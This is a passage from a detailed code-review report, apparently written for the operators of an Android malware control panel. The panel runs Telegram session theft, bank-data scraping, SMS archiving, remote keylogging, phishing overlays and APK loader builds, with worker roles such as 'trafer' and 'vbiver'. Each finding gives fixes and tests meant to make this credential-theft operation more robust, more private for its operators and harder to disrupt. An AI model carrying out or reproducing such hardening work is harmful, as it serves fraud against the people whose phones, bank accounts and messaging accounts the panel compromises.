ship `python3`. `server/builder.go:920-950` only scans Windows SDK paths when
`ANDROID_HOME` is absent.

**Failure path:** a Windows server reaches the identity check of every build
and fails with “aapt não encontrado”, even though the SDK is installed. A
Linux server without a `python-is-python3` shim fails at the protection steps.
A Linux server without `ANDROID_HOME` fails earlier despite an SDK in
`~/Android/Sdk`.

**Minimal fix:** try `name+".exe"` on Windows (or use `exec.LookPath`);
resolve `python3` then `python`; add common Linux SDK locations.

**Test:** factor the candidate expansion into a pure helper and test the
Windows/Unix lists; keep the current Linux build green.

---

## P3

### P3-1. Build jobs and logs are never evicted; status is readable by any session

**Where:** `server/builder.go:212-214` stores every `Job` forever; no delete in
the package; log capped at ~400 lines per job. `GET /api/build/status` has no
role or ownership check (`server/routes_data.go:340-358`).

**Failure path:** every build leaves a Job (and up to ~400 log lines, paths,
package, error text) in memory permanently. Any authenticated user can read
job logs by ID, including from campaigns they cannot otherwise manage.

**Minimal fix:** prune terminal jobs after N/age (the build folder prune can
drive the same retention), and gate status by role or job ownership.

**Test:** run/complete N stub jobs and assert the map stops growing; query
status as a trafer/vbiver.

### P3-2. Debug and archive mutex maps never shrink

**Where:** `server/debug.go:83-89` (one `devDbg` per UID, includes up to 500
events), `server/grabstore.go:36-39`, `server/smsarchive.go:40-43`,
`server/notifarchive.go:35-38` (per-UID mutexes never deleted, even by
`DeleteDevice`), `server/overlays.go:269-312` (unbounded mappings).

**Failure path:** churn/removal leaves entries forever; a deleted UID still
appears in `/api/debug` with old events. Overlay mappings are appended per
UID+package with no cap, and every `foreground_app` scans them linearly.

**Minimal fix:** delete map entries in `DeleteDevice`/user cleanup and expire
debug entries; cap mappings per device (or index by UID).

**Test:** remove a device and assert debug/archive maps no longer contain the
UID; cap mappings and assert a new mapping is rejected/evicted.

### P3-3. New-device notification stays pending forever when Telegram is off

**Where:** `server/hub.go:2706-2712` returns on nil TG/`SendInfo=false` without
deleting `pendingNotify[uid]`; `notified` is never set and no new hello
schedules another fallback.

**Failure path:** devices that connect while Telegram is disabled stay in
`pendingNotify` for the process lifetime and are never notified after the
operator enables Telegram (only a fresh device would be).

**Minimal fix:** delete the pending mark when the feature is disabled, or
re-evaluate all pending devices on config change.

**Test:** connect a stub device with `tg == nil`, then attach a sender and call
`tryNotifyLocked`; assert the entry is gone and a send happens.

### P3-4. Russia flag branch is dead

**Where:** `server/hub.go:2924-2930` compares `country == "RU"` but
`countryFromNumber` (`hub.go:2843-2854`) returns full labels such as
`"🇷🇺 Russia"`.

**Failure path:** Russian numbers get the generic 🗺️, never 🇷🇺; no functional
impact but the code is misleading.

**Minimal fix:** compare with `strings.HasPrefix(country, "RU")` or have
`countryFromNumber` return a code plus label.

**Test:** assert `formatDeviceNotify` for a `+7` number contains `🇷🇺`.

### P3-5. Origin matching ignores scheme/port and trusts every localhost origin

**Where:** `server/auth.go:455-469` accepts `host == localhost/127.0.0.1/::1`
unconditionally, and `X-Forwarded-Host`/`extra` comparisons use only
`Hostname()`.

**Failure path:** any local web page (any port, any project dev server) can
open the authenticated panel WebSocket and read data (WS is not CORS-limited).
On a shared host, another service on a sibling port of the panel hostname is
also accepted for WS because the port is discarded; `http://` and `https://`
are equivalent.

**Minimal fix:** compare normalized `scheme://host:port` for configured
origins; make localhost acceptance a documented toggle rather than permissive
for all local pages.

**Test:** origin `http://public.example:1234` against
`https://public.example`; assert current true and document/expect exact-origin
false after the fix.

### P3-6. Login, logout and invite acceptance have no Origin check

**Where:** `server/routes_auth.go:10-11,19` — these are outside `RequireJSON`.

**Failure path:** login CSRF (victim is logged into an attacker-supplied
account), forced logout via a cross-site form, and invite acceptance into an
attacker account. SameSite=Lax does not send the session cookie on cross-site
POST, but all three still mutate cookie state.

**Minimal fix:** apply the same `originAllowed` check to these POSTs (allow
empty Origin for CLI).

**Test:** POST with `Origin: https://evil` and assert 403; same-origin/empty
passes.

### P3-7. API/download endpoints use the page middleware (`302` to `/login`)

**Where:** `GET /api/domains` (`server/routes_public.go:86-93`) and
`GET /api/tg-steal/{id}/session-file` (`server/routes_transfer.go:213`).

**Failure path:** a `fetch('/api/domains')` follows the redirect and gets HTML;
the panel's `.json()` throws (it is caught, so the server list is empty). API
clients see 302 instead of the documented 401.

**Minimal fix:** use `RequireJSON` for `/api/domains`; for the session-file
download use a dedicated middleware that returns 401 for API clients and can
still redirect normal navigation.

**Test:** unauthenticated GET of both, assert 401 JSON (or a 302 only for
`Accept: text/html` on the download).

### P3-8. Trafer config redaction leaves Telegram identifiers and listen

**Where:** `server/routes_data.go:112-120` clears token/AI/module/mirror/Redis
but leaves `Telegram.OwnerID`, `ChatID`, `FallbackNumber` and `Listen`.

**Failure path:** a trafer (a build-only role, often external) learns the
operator's Telegram user/chat and fallback number. Low sensitivity but easy to
strip.

**Minimal fix:** zero the whole `Telegram` block except `SendInfo` for
trafegadores, or define an explicit public config view.

**Test:** role trafer GET `/api/config`; assert the fields are empty.

### P3-9. Secret-bearing files are world-readable

**Where:** `server/.env` `0644`, `server/tg_config.json` `0644` (contains
`api_hash`), `server/config.json.bak` `0644` (contains the old bot token and
chat IDs). `config.json`, `data/users.json`, campaign JSON/JKS are correctly
`0600`.

**Failure path:** another local UNIX user can read the Telegram API hash/token,
owner password if `.env` is used, and old deployment details.

**Minimal fix:** `chmod 600` these files (and the `.bak`), or move secrets to
one `0600` env file not copied into backups blindly.

**Test:** packaging/check script asserts the modes.

### P3-10. Uploaded avatar temp files leak when a queued job is lost

**Where:** `server/routes_data.go:277-292` creates `uploads/avatar-*`; only
`builder.prepareOverlay` removes it (`server/builder.go:643`) after the job
starts. Nothing prunes `uploads/avatar-*`.

**Failure path:** jobs submitted before a restart stay in the channel only in
memory; their avatars remain forever (up to 2 MB each). A build failing before
`prepareOverlay` (e.g. `RemoveAll` error) also leaks. `pruneBlobs` only matches
`blob-*`.

**Minimal fix:** upload avatars into the build output directory after the job
is persisted, or delete job temp files at startup/prune; add an age-based
cleanup for `uploads/avatar-*`.

**Test:** simulate a restart with a queued job (or call Submit then drop the
queue) and assert the avatar file is gone after startup cleanup.

### P3-11. Campaign delete can race with build submission

**Where:** `server/routes_data.go:177-184` checks `CampaignBusy(id)` then calls
`Delete`; `POST /api/build` does `Get` → `AllocateVersionCode` → `Submit` with
no shared lock.

**Failure path:** delete passes the busy check, then a build reads/allocates
and enqueues; `Delete` removes the keystore. The queued job burns a versionCode
and fails at step 2 (“keystore ausente”). Rare, but the operator sees a generic
build error.

**Minimal fix:** mark the campaign “deleting” under the campaign lock and have
Submit/allocation re-check, or serialize delete with the build queue.

**Test:** with hooks, interleave `CampaignBusy=false` → `Get` → `Delete` →
`Submit` and assert a clean 409 or a still-valid key.

### P3-12. Mirror `X-Build-Name` fallback writes `meta.json` non-atomically

**Where:** `server/routes_misc.go:249-260` calls `os.WriteFile(metaPath, ...)`
directly, although the preceding APK write uses temp+rename (and the comment
says “atomically”); the write error is ignored.

**Failure path:** a panel/loader GET concurrent with this write can read a
partial JSON object and fail to parse, even though the APK itself is atomic.

**Minimal fix:** reuse a temp+rename helper (and `Sync`) for this meta write;
log/surface the error.

**Test:** write a large `X-Build-Name`, race repeated meta GETs, assert every
response parses.

### P3-13. Session tokens are accepted in the query string; logout only revokes the cookie copy

**Where:** `server/auth.go:377-383` (`token` query fallback) and
`server/users.go:95-108` (logout reads only the cookie).

**Failure path:** a token used as `?token=` in a copied URL stays valid after
logout (only the cookie token is deleted), and can appear in history/logs.
Most panel traffic uses the cookie, so impact is small.

**Minimal fix:** document the query token as an API convenience; on logout
also delete `r.URL.Query().Get("token")`; keep `Referrer-Policy` (already
same-origin).

**Test:** log in, use the query token, POST logout with only that token, assert
the next API call is 401.

### P3-14. Sensitive API responses have no `Cache-Control`

**Where:** `server/main.go:112-116` (`writeJSON` sets only content type); panel
HTML/APKs correctly use `no-store`.

**Failure path:** SMS, bank data, config (bot token) and logs can be retained in
browser disk cache and shown after logout on a shared machine. GET APIs have no
validators, so heuristic caching applies.

**Minimal fix:** a middleware adding `Cache-Control: no-store` for `/api/*`
(except explicitly cacheable endpoints) or set it in `writeJSON`.

**Test:** assert the header on `/api/sms` and `/api/config`.

### P3-15. AI rate state is not persisted; provider responses are stored uncapped

**Where:** `server/hub.go:220` (`AiLastAnalyzeAt json:"-"`),
`server/ai.go:50-55` (12 h limit), `server/ai.go:190,217-223` (response stored
in `devices.json`).

**Failure path:** a restart resets the 12 h window for every device, allowing a
worker to repeat paid calls. A large NeAI response is copied into the device
record and persisted without a length limit; it is also echoed back in errors.

**Minimal fix:** persist the timestamp (or a separate small table), cap the
cached text, and truncate provider error bodies.

**Test:** restart the store with a recorded timestamp and assert 429; feed a
large stub response and assert the stored length is capped.

### P3-16. Public build metadata and retention can strand installed loaders

**Where:** `GET /download` is public (`server/routes_transfer.go:16-49`), meta
includes `worker_nick`, `campaign_name`, original `avatar_name`
(`server/builder.go:553-568`), and `pruneBuilds` keeps only 50 directories
(`server/builder.go:304,1131-1149`).

**Failure path:** job IDs (timestamp + 8 hex) can be recovered from a public
loader/APK or guessed, exposing campaign/worker details. A loader whose job is
pruned cannot fetch meta/main if the installed main is missing (the normal
fast path avoids it, so impact is low).

**Minimal fix:** document the metadata exposure, keep job dirs referenced by
recent loaders longer (or fall back to `/main.apk` when the job 404s), and
consider rate-limiting `/download`.

**Test:** fetch a random-but-valid job meta unauthenticated; prune and assert
the documented fallback/failure behavior.

### P3-17. State files are renamed without fsync, and the process has no graceful shutdown

**Where:** most stores call `os.WriteFile(tmp)` + `os.Rename` with no
`Sync`/directory sync (`server/auth.go:104-107`, `invites.go:70-73`,
`teams.go:55-58`, `tw_store.go:84-88`, `hub.go:616-619`, `dex.go:66-77`,
`config.go:197-203`). `main` has no `signal.Notify`/`Server.Shutdown`
(`server/main.go:118-217`); hub saves and build jobs are asynchronous.

**Failure path:** SIGTERM during a save or a power loss can leave a zero-length
file or lose the most recent rename; restart discards in-flight jobs and
queued commands. Only `copyFile` and the mirror PUT path call `Sync`.

**Minimal fix:** `Sync` the temp file (and ideally the directory) in the shared
write-atomic helpers, and add a signal handler that stops accepting requests,
waits for the save loop, and cancels builds before exit.

**Test:** refactor the atomic writer to injectable FS and assert `Sync`/rename
order; integration: SIGTERM after a mutation and assert the file parses and
contains it.

### P3-18. Deleting a user/device leaves long-lived personal artifacts

**Where:** `server/auth.go:315-335` removes only the user row; team
`MemberIDs`, devices (keyed by nick), logs, overlays, steal/TG histories,
wallet entries and debug events remain. `RemoveDevice` likewise leaves
steal/TG/wallet/overlay/log/debug data (`server/hub.go:2789-2799`).

**Failure path:** after deleting a worker/device for privacy or compromise,
their SMS/bank/TG session names still exist; a recreated worker with the same
nick instantly sees the old devices, and deleted UIDs still show in debug.
Some retention is intentional, but it is undocumented and inconsistent.

**Minimal fix:** decide a retention matrix; clear team membership on user
delete, and expose “delete artifacts too” or a scheduled purge for device
deletion.

**Test:** delete a user and assert team membership is gone; delete a device and
assert the documented artifact set is removed.

### P3-19. Failed/cancelled steal sessions are saved twice

**Where:** `server/steal.go:213` (`defer s.saveSession`), `624` (`fail` saves),
`163` (`Cancel` saves), and `654-675` (`saveSession` always appends instead of
updating by session ID).

**Failure path:** any failed or cancelled attempt appends 2+ identical-ish
history records; `/api/steal` shows duplicates. The TG store already updates by
ID (`tg_steal.go:294-305`), so this is a one-sided gap.

**Minimal fix:** update an existing record with the same session ID (or save
once from the run defer only).

**Test:** start a session that fails immediately with a stub and assert exactly
one history row.

### P3-20. TG steal goroutine has no panic recovery

**Where:** `server/tg_steal.go:106-109`; compare `server/steal.go:110-118`,
which recovers and calls `fail`.

**Failure path:** a panic in the Python/scanner/session path unwinds the
goroutine (the process survives) but the semaphore is released by the defer
while the session remains `running` forever. `Start` then reuses this stale
“active” session and no new steal can run for that UID until restart.

**Minimal fix:** add the same `recover` that calls `fail(sess, ...)`.

**Test:** inject a panic point (e.g. a nil hook) and assert the session ends
`failed` and the semaphore is free.

### P3-21. TG chat dump/broadcast have no per-session dedupe; `/chats` body is unbounded

**Where:** `server/routes_transfer.go:178-194` decodes the body with no limit
and always starts `go DumpChats`; `server/tg_steal.go:322-347` has no in-flight
check (the `DumpLoading` flag is set inside the goroutine), and
`server/tg_steal.go:783-818` starts a 30-minute broadcast with no dedupe.
`OwnsSession` (`tg_steal.go:203-219`) re-reads the full history file on every
request.

**Failure path:** spamming `/chats` starts many Pyrogram connections for one
session; a multi-MB body can allocate arbitrary memory; after many dumps,
history (with full chat blobs) grows to tens of MB and every ownership check
reads it all.

**Minimal fix:** limit the body, set/check an in-flight flag synchronously
before `go`, cap stored chats/history, and keep a small ID/owner index instead
of scanning full history.

**Test:** POST `/chats` twice rapidly and assert one upstream run; POST a 10 MB
UID and assert 400/limit.

### P3-22. Secret comparisons are not constant-time

**Where:** `server/routes_misc.go:191` (`X-Mirror-Key != key`) and
`server/dex.go:113` (`X-Module-Key != key`).

**Failure path:** local-network timing attacks could recover a key byte by
byte; over the internet it is mostly theoretical, but the peer-sync path
already uses `subtle.ConstantTimeCompare`.

**Minimal fix:** use `subtle.ConstantTimeCompare` for both header checks.

**Test:** unit-test a helper with equal/different/empty values.

### P3-23. Crypto RNG failures produce all-zero credentials/tokens silently

**Where:** `server/auth.go:144-148` ignores `rand.Read`'s error; session
tokens, user IDs, team IDs and the generated owner password all use it.

**Failure path:** if `crypto/rand` fails persistently, every token becomes 64
zeros (session collision across users) and the generated owner password is 24
zeros; the panel still starts.

**Minimal fix:** return an error and fail closed on startup/login, or mix in a
timestamp only for non-security IDs and reject zero tokens.

**Test:** make an injectable reader return an error and assert provisioning
surfaces it (after refactor).

### P3-24. Dead code, documentation drift and stale config artifacts

**Where:** `server/screen.go:10` `writeBinaryLocked`, `screen.go:41`
`screenEventToWatchersLocked`, `server/redis.go:147` `getDeviceServer`,
`UIClient.conn`, `normalizeOverlayMode`/`errOverlayBadMode`
(`server/overlays_api.go:241-250`) are unused. `server/README.md:187` documents
`POST /api/dex/source`, which is not registered (only GET `/api/dex/source`
and POST `/api/dex/build`). `config.json.bak` (ignored) and the tracked
`server_build_id.txt` are stale runtime leftovers.

**Failure path:** operators follow the wrong DEX endpoint and get 405; dead
helpers hide intended behaviour; stale `.bak` carries old secrets (also
P3-9).

**Minimal fix:** delete unused symbols, correct the README route list, and
either remove or `.gitignore` the runtime files.

**Test:** `go vet` already proves unused functions compile; add a route-table
test asserting documented endpoints exist (and optionally a `deadcode` check).

---

## Findings by severity

| Severity | Count |
| --- | ---: |
| P0 | 1 |
| P1 | 5 |
| P2 | 28 |
| P3 | 24 |
| **Total** | **58** |

### Highest-value next actions

1. Escape the device name in the statistics chart (P0-1).
2. Bound/evict the public device roster and add a device registration secret
   (P1-1, P2-1).
3. Fix the remote-keylog nil dereference and add the UI read deadline/heartbeat
   (P1-2, P1-3).
4. Replace the unordered GrabStore goroutines with an ordered writer and deep
   copy bank scrapes (P1-4, P1-5).
5. Simplify/atomicize persistence: recovery for corrupt files, propagated save
   errors, fsync and graceful shutdown (P2-21, P2-22, P3-17).
